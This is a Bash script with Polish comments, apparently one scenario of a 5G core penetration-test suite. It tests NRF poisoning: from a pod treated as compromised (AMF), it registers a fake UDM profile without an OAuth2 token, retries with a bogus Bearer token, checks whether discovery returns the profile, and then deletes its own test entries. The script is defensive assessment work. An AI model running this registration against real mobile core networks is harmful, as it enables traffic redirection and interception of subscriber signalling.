#!/usr/bin/env bash
# S7 — Zatrucie NRF. Z przejętego poda (AMF) próba zarejestrowania we NRF własnego,
# nieistniejącego profilu NF (fałszywy nfInstanceId) BEZ tokenu OAuth2, i sprawdzenie,
# czy discovery go zwraca (czyli czy inna NF mogłaby zostać przekierowana na atakującego).
# PO TEŚCIE usuwamy WYŁĄCZNIE własną (testową) instancję. Nigdy nie wyrejestrowujemy
# prawdziwych NF. Zapisujemy też, czy NRF w ogóle wymaga tokenu (nagłówek Authorization).
# Tryb: --out <katalog>
set -uo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
# shellcheck source=scripts/lib.sh
source "${SCRIPT_DIR}/../lib.sh"
parse_out "$@"
need_kubectl
ns_exists || die "Namespace $NS nie istnieje."

OUTFILE="${OUT}/s7_nrf_poisoning.txt"
exec > >(tee "$OUTFILE") 2>&1

NRF_URL="http://nrf-nnrf:8000"
FAKE_ID="s7test-$(date +%s)-0000-0000-000000000000"
FAKE_IP="10.244.0.250"

section "S7 — ZATRUCIE NRF (rejestracja fałszywego profilu NF)"
echo "Data: $(date -Is) | Namespace: $NS | NRF: $NRF_URL"
echo "Model: napastnik w przejętym podzie AMF rejestruje własny, nieistniejący nfInstanceId"
echo "jako np. udm/ausf, żeby inna NF przez discovery wybrała go jako cel (MITM/DoS logiczny)."
echo "fakeId: $FAKE_ID"

POD="$(nf_pod amf)"
[ -z "$POD" ] && die "Brak poda nf=amf w $NS."
echo "Pod źródłowy: $POD"

curl_in_pod() { pod_exec "$POD" -- curl -s -m 8 -w '\n%{http_code}' "$@" 2>/dev/null; }

BODY=$(cat <<JSON
{"nfInstanceId":"${FAKE_ID}","nfType":"UDM","nfStatus":"REGISTERED",
 "ipv4Addresses":["${FAKE_IP}"],
 "nfServices":[{"serviceInstanceId":"s7-svc","serviceName":"nudm-sdm",
   "versions":[{"apiVersionInUri":"v2","apiFullVersion":"2.0.0"}],
   "scheme":"http","nfServiceStatus":"REGISTERED",
   "ipEndPoints":[{"ipv4Address":"${FAKE_IP}","transport":"TCP","port":8000}]}]}
JSON
)

section "1) PUT rejestracja BEZ tokenu OAuth2"
r="$(curl_in_pod -X PUT -H 'Content-Type: application/json' -d "$BODY" \
	"${NRF_URL}/nnrf-nfm/v1/nf-instances/${FAKE_ID}")"
code="$(echo "$r" | tail -1)"; resp_body="$(echo "$r" | sed '$d')"
echo "HTTP $code"
case "$code" in
	200|201) echo "WERDYKT rejestracja: POSSIBLE — NRF przyjęła profil bez tokenu" ;;
	401|403) echo "WERDYKT rejestracja: BLOCKED — NRF odmówiła (brak tokenu wymagany)" ;;
	*) echo "WERDYKT rejestracja: niejednoznaczne (HTTP $code)"; echo "$resp_body" | head -c 300 ;;
esac

section "2) Czy NRF wymaga tokenu w ogóle? (próba z losowym/błędnym Bearer)"
r2="$(curl_in_pod -X PUT -H 'Content-Type: application/json' \
	-H 'Authorization: Bearer invalid-token-xyz' -d "$BODY" \
	"${NRF_URL}/nnrf-nfm/v1/nf-instances/${FAKE_ID}-tok")"
code2="$(echo "$r2" | tail -1)"
echo "HTTP (token nieprawidłowy) $code2"
if [ "$code2" = "401" ] || [ "$code2" = "403" ]; then
	echo "NRF ODRZUCIŁA błędny token -> waliduje Authorization."
elif [ "$code2" = "200" ] || [ "$code2" = "201" ]; then
	echo "NRF przyjęła zapytanie mimo błędnego tokenu -> NIE sprawdza Authorization (OAuth2 wyłączony)."
	# usuń drugą instancję testową od razu (nie potrzebna dalej)
	curl_in_pod -X DELETE "${NRF_URL}/nnrf-nfm/v1/nf-instances/${FAKE_ID}-tok" >/dev/null 2>&1 || true
fi

section "3) Discovery — czy inna NF zobaczyłaby nasz fałszywy profil jako UDM?"
r3="$(curl_in_pod "${NRF_URL}/nnrf-disc/v1/nf-instances?target-nf-type=UDM&requester-nf-type=AMF")"
code3="$(echo "$r3" | tail -1)"; disc_body="$(echo "$r3" | sed '$d')"
echo "HTTP $code3"
FOUND=0
if echo "$disc_body" | grep -q "$FAKE_ID"; then
	FOUND=1
	echo "WERDYKT discovery: POSSIBLE — discovery zwraca nasz fałszywy profil UDM ($FAKE_IP)"
	echo "  -> AMF/inna NF mogłaby zostać przekierowana do atakującego (przechwycenie ruchu SBI)."
else
	echo "WERDYKT discovery: BLOCKED/nie-widoczne — fałszywy profil nie pojawił się w discovery"
fi

section "4) Czyszczenie — usuń WYŁĄCZNIE własną testową instancję"
dr="$(curl_in_pod -X DELETE "${NRF_URL}/nnrf-nfm/v1/nf-instances/${FAKE_ID}")"
dcode="$(echo "$dr" | tail -1)"
echo "DELETE ${FAKE_ID} -> HTTP $dcode"
echo "Uwaga: NIE dotykamy żadnej realnej instancji NF (amf/smf/udm/... zarejestrowanych w NRF)."

section "S7 — PODSUMOWANIE"
echo "NRF wymaga tokenu OAuth2: $([ "${code2:-}" = 401 ] || [ "${code2:-}" = 403 ] && echo TAK || echo NIE)"
echo "Rejestracja fałszywego profilu bez tokenu: HTTP $code"
echo "Widoczny w discovery: $([ "$FOUND" -eq 1 ] && echo TAK || echo NIE)"
log "Zapisano: $OUTFILE"
